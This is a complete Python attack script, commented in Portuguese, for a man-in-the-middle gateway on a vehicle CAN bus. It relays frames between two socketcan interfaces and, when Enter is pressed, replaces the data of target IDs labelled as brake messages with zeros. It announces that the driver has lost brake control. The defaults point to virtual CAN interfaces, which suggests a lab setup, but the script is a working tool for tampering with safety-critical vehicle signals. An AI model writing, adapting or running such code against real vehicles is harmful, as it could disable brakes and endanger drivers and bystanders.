import argparse
import time
import threading
import can
import sys

CAN_INTERFACE = "socketcan"

class MitmGateway:
    def __init__(self, in_bus, out_bus, mitm_targets, mitm_payloads):
        self.in_bus = in_bus
        self.out_bus = out_bus
        self.mitm_targets = set(mitm_targets) if mitm_targets else set()
        self.mitm_payloads = mitm_payloads if mitm_payloads else {}
        self._last_print_time = 0
        
        self.attack_active = False # Começa desativado (Pass-Through)
        self.running = True

    def _process_and_send(self, msg):
        arb_id = msg.arbitration_id

        # Se o ataque estiver ativo e for um alvo, altera
        if self.attack_active and arb_id in self.mitm_targets:
            fake_data = self.mitm_payloads.get(arb_id)
            if fake_data is not None:
                msg.data = bytearray(fake_data)
                now = time.monotonic()
                if now - self._last_print_time > 1.0:
                    print(f"\n[ATACANDO] Freio 0x{arb_id:03X} modificado para {msg.data.hex().upper()}!")
                    self._last_print_time = now

        # Reenvia para o carro (sempre, seja pass-through ou ataque)
        try:
            self.out_bus.send(msg)
        except can.CanError:
            pass 

    def can_worker(self):
        while self.running:
            try:
                msg = self.in_bus.recv(timeout=0.1)
                if msg:
                    self._process_and_send(msg)
            except can.CanError:
                pass
            except Exception as e:
                print(f"[CAN] Erro: {e}")
                self.running = False

    def keyboard_worker(self):
        # Lê o input do utilizador (ENTER) no terminal
        while self.running:
            try:
                input()
                self.attack_active = not self.attack_active
                if self.attack_active:
                    print("\n>>> [MODO ATAQUE ATIVADO] O condutor perdeu o controlo do freio! <<<")
                else:
                    print("\n>>> [MODO PASSIVO RESTAURADO] O condutor recuperou o controlo. <<<")
            except EOFError:
                break
            except KeyboardInterrupt:
                self.running = False
                break

    def run(self):
        t_can = threading.Thread(target=self.can_worker, daemon=True)
        t_kb = threading.Thread(target=self.keyboard_worker, daemon=True)
        
        t_can.start()
        t_kb.start()

        print("==============================================")
        print("MitM Gateway Iniciado (MODO PASSIVO)")
        print("O carro está funcionando normalmente.")
        print("==============================================")

        try:
            while self.running and t_can.is_alive():
                time.sleep(0.5)
        except KeyboardInterrupt:
            print("\nEncerrando MitM...")
            self.running = False


def main():
    parser = argparse.ArgumentParser(description="MitM Attack com ativação por tecla")
    parser.add_argument("--in-legit", default="vcan0")
    parser.add_argument("--out", default="vcan2")
    parser.add_argument("--mitm-targets", default="0x601,0x604")
    parser.add_argument("--mitm-payload", default="00,00,00,00;00")
    args = parser.parse_args()

    targets = [int(x.strip(), 16) for x in args.mitm_targets.split(",")]
    payload_strs = args.mitm_payload.split(";")
    mitm_payloads = {}
    for i, t in enumerate(targets):
        if i < len(payload_strs):
            mitm_payloads[t] = bytes.fromhex(payload_strs[i].replace(",", ""))

    print(f"[MitM] Conectando a {args.in_legit} e {args.out}...")
    in_bus = can.interface.Bus(channel=args.in_legit, interface=CAN_INTERFACE)
    out_bus = can.interface.Bus(channel=args.out, interface=CAN_INTERFACE)

    gateway = MitmGateway(in_bus, out_bus, targets, mitm_payloads)
    
    try:
        gateway.run()
    finally:
        in_bus.shutdown()
        out_bus.shutdown()

if __name__ == "__main__":
    main()
